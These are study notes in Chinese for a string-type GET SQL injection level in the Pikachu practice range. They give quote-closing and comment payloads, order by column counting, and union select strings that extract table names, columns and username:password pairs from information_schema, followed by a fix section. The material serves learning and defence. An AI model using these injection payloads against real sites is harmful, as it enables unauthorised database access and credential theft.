# 字符型注入（GET）—— 闭合单引号 + 注释收尾

- **原理**：参数被夹在一对单引号中间（`where name = '$name'`），直接写 `admin and 1=2` 会被整串当成一个名字去查，条件根本不生效。必须补一个 `'` 把前面的引号闭合，让后面的内容逃出字符串变成 SQL 代码，再用注释符废掉原 SQL 末尾那个落单的引号。
- **条件**：参数字符串直接拼接进 SQL、单引号未转义、没有参数化查询；本关参数在 URL（GET），改动位置是地址栏或 Repeater 的 URL。
- **适用场景**：`select ... from member where name = '$name'` 这类查询。和数字型是同一套「注入点 → 列数 → union → 库表字段数据」，差别只在每步 payload 外面要裹一层 `' ... -- ` 外壳。

## 题目信息

| 项目 | 内容 |
| --- | --- |
| 分类 | Pikachu → SQL-Inject → 字符型注入(get) |
| 页面 | `/pikachu-master/vul/sqli/sqli_str.php?name=admin&submit=查询` |
| 工具 | 浏览器地址栏 / Burp Suite Repeater |
| 目标 | 闭合引号确认注入 → `order by` 摸列数 → `union` 找回显 → 库表字段数据 |

## 页面功能

参数在 URL 里，后端 SQL 大致是：

```sql
select id, email from member where name = '$name'
```

注入的本质是“逃出字符串”：

```sql
输入：admin' and 1=2 -- 
拼成：where name = 'admin' and 1=2 -- '
              ↑闭合      ↑条件    ↑注释掉剩余引号
```

## 与数字型注入的区别

| 对比项 | 数字型注入(post) | 字符型注入(get) |
| --- | --- | --- |
| 参数位置 | POST 请求体 `id=1` | URL 里的 `name=admin` |
| 后端 SQL | `where id = $id` | `where name = '$name'`（外面有单引号） |
| 关键动作 | 直接接条件 | 先闭合引号 → 接条件 → 注释掉多余引号 |
| 修改位置 | Repeater 请求体 | 地址栏或 Repeater 的 URL |

## 前置知识点

**1. 为什么要闭合，怎么推出来**

关卡名是「字符型」、参数是文字 `admin`，后端必须用引号包住，否则 `where name = admin` 会把 `admin` 当列名直接报错。这是推导。

验证靠现象：

- `admin'` → 引号不配对，报 SQL 语法错；
- `admin' -- ` → 恢复正常，说明闭合和注释都成功了。

**2. 注释符的讲究**

`-- ` 在 MySQL 里后面**必须跟一个空格**才算注释。地址栏末尾的空格容易被吞掉，用 `+` 或 `%20` 最稳。也可以用 `%23`（`#` 的编码），但别直接写 `#`——浏览器会把它当成锚点，后面的内容根本不发给服务器。

**3. 语句内部不能再出现单引号**

外壳已经用了一对 `'`，语句内部再写字符串常量会把 SQL 截断。替代方案是用十六进制表示法：`0x3a` 就是冒号 `:`，`0x7573657273` 就是 `users`。

**4. 基准数据必须真实存在**

必须用一个确认存在的用户名做对照。`admin` 在 Pikachu 的 member 表里并不存在（本关用 `allen`，来自上一关数字型 `id=2` 的回显）。基准选错，真假条件都会返回「不存在」，看起来像注入失败。

**5. 真假探针要成对用**

`and 1=1` 是恒真的「真探针」，本身不改变结果；必须和 `and 1=2` 这个「假探针」对比：一个有数据、一个没数据，才证明条件被执行。只在确认注入点时用。

## 测试流程

**步骤 1：确认注入点**

先用真实存在的用户名做基准：

```text
name=allen                → 查到 allen（基准）
name=allen' and 1=1 --    → 仍查到 allen（真条件不影响结果）
name=allen' and 1=2 --    → 提示「您输入的username不存在」（假条件生效）
```

一真一假有差异 → 字符型注入点确认。

**步骤 2：order by 摸列数**

```text
name=allen' order by 1 --   → 正常
name=allen' order by 2 --   → 正常
name=allen' order by 3 --   → 报错 Unknown column '3' in 'order clause'
```

列数为 **2**（与数字型相同，查 `id, email`）。判据只看报不报错。

**步骤 3：union 找回显位**

```text
name=xxx' union select 1,2 -- 
```

`xxx` 是不存在的名字，让前半查询返回空，union 结果顶到第一行；`1,2` 对齐 2 列。页面显示数字 → 回显位找到。

**步骤 4：库 → 表 → 字段 → 数据**

每句都带 `' ... -- ` 外壳、保持 2 个表达式、语句内部不出现单引号。

- 库名：`name=xxx' union select 1,database() -- `
- 表名：`name=xxx' union select 1,group_concat(table_name) from information_schema.tables where table_schema=database() -- `
- 字段名（避开引号冲突）：`name=xxx' union select 1,group_concat(table_name,0x3a,column_name) from information_schema.columns where table_schema=database() -- `
- 取数据：`name=xxx' union select 1,group_concat(用户名字段,0x3a,密码字段) from 目标表名 -- `

第三步一次把「表名:字段名」全列出来，不需要写任何带引号的表名字符串；第四步用上一步拿到的真实表名、字段名替换占位。

URL 编码后的样子（空格用 `+`，`-- ` 写成 `--+`）：

```text
http://127.0.0.1/pikachu-master/vul/sqli/sqli_str.php?name=xxx'+union+select+1,group_concat(table_name)+from+information_schema.tables+where+table_schema=database()+--+&submit=查询
```

## Payload

| 目的 | payload（`name=` 之后） | 预期现象 |
| --- | --- | --- |
| 基准 | `allen` | 查到 allen |
| 真探针 | `allen' and 1=1 -- ` | 仍查到 allen |
| 假探针 | `allen' and 1=2 -- ` | username 不存在 |
| 测列数 | `allen' order by 1/2/3 -- ` | 1、2 正常，3 报错 → 2 列 |
| 找显位 | `xxx' union select 1,2 -- ` | 页面显示 1、2 |
| 库名 | `xxx' union select 1,database() -- ` | `pikachu` |
| 表名 | `xxx' union select 1,group_concat(table_name) from information_schema.tables where table_schema=database() -- ` | 逗号分隔的表名 |
| 表名+字段 | `xxx' union select 1,group_concat(table_name,0x3a,column_name) from information_schema.columns where table_schema=database() -- ` | `表名:字段名` 列表 |
| 取数据 | `xxx' union select 1,group_concat(用户名字段,0x3a,密码字段) from 目标表名 -- ` | `用户名:密码` 列表 |

## 操作步骤

1. 浏览器打开关卡页，先在地址栏用 `allen` 确认基准回显正常。
2. 依次试 `allen'`（应报语法错）与 `allen' -- `（应恢复正常），验证闭合 + 注释可行。
3. 用 `allen' and 1=1 -- ` 与 `allen' and 1=2 -- ` 对比，确认注入点。
4. `order by 1/2/3` 定列数 2。
5. `xxx' union select 1,2 -- ` 找显位，再换 `database()` 拿库名。
6. 用 `0x3a` 分隔一次列出表名与字段名，最后取出账号密码。

## 踩坑记录

1. **`-- ` 后面必须有空格**：MySQL 才认它是注释。地址栏末尾空格易被吞，用 `+` 或 `%20`；也可用 `%23`，但别直接写 `#`（会被浏览器当锚点，不发给服务器）。
2. **闭合和注释缺一不可**：只加 `'` 不注释 → 末尾原 SQL 的单引号落单，报语法错；只注释不闭合 → 内容仍在字符串里，条件不生效。
3. **基准数据要真实存在**：用 `admin` 时真假条件都提示「不存在」，误以为注入失败，其实 admin 本来就不在表里。
4. **`and 1=1` 单独发没意义**：恒真不改变结果，必须与 `and 1=2` 成对比较。
5. **字符型语句内部禁止再出现单引号**：会与开头的外壳 `'` 冲突，把 SQL 截断；字符串常量改用 `0x...` 十六进制。
6. **union 永远 2 列**：用不上的位置填 `1` 或 `2` 占位。
7. **`xxx` 的作用**：让前半查询查不到，页面只显示第一行时 union 结果才能顶上来。

## 排错清单

| 现象 | 排查方向 |
| --- | --- |
| 报 `near '' at line 1` 语法错 | 少了注释符，补 `-- `（带空格，URL 里写 `--+`） |
| 补了注释还提示「不存在」 | 基准用户名选错，换成确认存在的 `allen` |
| order by 3 报 `Unknown column '3'` | 正常现象，说明列数只有 2 |
| union 报列数不一致 | 表达式个数不是 2，用 `1` 占位 |
| union 有结果但页面看不到 | 没加 `xxx'`，前半查询把结果顶掉了 |
| 语句写到一半报错 | 语句内部出现了单引号，改用 `0x...` |
| `#` 之后的内容不生效 | `#` 被浏览器当锚点，改用 `%23` |

## 疑问与解决全记录

| # | 当时的疑问 | 解答与解决方式 |
| --- | --- | --- |
| 1 | 字符型注入(get) 的思路是什么？ | 与数字型同一套「注入点 → 列数 → union → 库表字段数据」，只是参数在 URL 且每步要裹 `' ... -- ` 外壳。 |
| 2 | 怎么看出来要闭合引号？ | 推出来的：关卡名是字符型、参数是文字 `admin`，后端必用引号包住。验证：`admin'` 报语法错、`admin' -- ` 恢复正常。 |
| 3 | 输入 `admin'+and+1%3D1` 报语法错 `near '' at line 1` | 少了注释符，末尾原 SQL 的单引号落单。报错恰恰证明闭合生效（`and 1=1` 已被当 SQL 解析），补 `-- ` 即可。 |
| 4 | 补了 `--+` 后不报错，但仍提示「username不存在」 | 不是注入失败，是基准用户名选错——`admin` 在表里本来就没有，换成真实存在的 `allen`。 |
| 5 | `and 1=1` 是干啥的？ | 恒真「真探针」，本身不改变结果；与 `and 1=2`「假探针」成对对比，一有数据一没数据才证明条件被执行。只在确认注入点时用。 |
| 6 | `order by 3` 报错 | 列数为 2（`order by 1`、`2` 正常）。 |
| 7 | `union select 1,2` 成功 | 回显位打通，进入取数据阶段。 |
| 8 | 后续语句怎么给全？ | 库 → 表 → 字段 → 数据 四条完整语句；特别提醒字符型里语句内部不能出现单引号，用 `database()` 和 `0x3a` 避开。 |

## 原理总结

1. **字符型多一道门**：输入被夹在引号里，先闭合再注入，是字符型与数字型唯一的结构差别。
2. **闭合 + 注释是固定搭配**：`'` 逃出字符串，`-- ` 收拾残留引号；少一个就报错或无效。
3. **控制变量法通用**：`and 1=1` 与 `and 1=2` 的差异，证明输入被当代码执行——这一点与数字型完全一致。
4. **列数决定 union 成败**：`order by` 探列 → 补齐 2 列 → `xxx'` 让结果可见。
5. **十六进制常量是字符型的利器**：`0x3a`、`0x7573657273` 绕开“语句内不能出现单引号”的限制。

## 修复方案

1. **参数化查询（首选）**：PDO 预处理或 `mysqli_stmt_bind_param`，输入永远只当数据。
2. **转义单引号**：`mysqli_real_escape_string` 处理后再拼接（只作为过渡手段，不如参数化彻底）。
3. **白名单校验**：用户名限制字符集与长度，如 `^[a-zA-Z0-9_]{1,20}$`。
4. **关闭详细报错**：避免 `Unknown column '3'`、`near '' at line 1` 这类信息外泄。
5. **数据库最小权限**：业务账号只保留必要表的查询权限，降低注入后的影响面。

- **Flag**：`________`
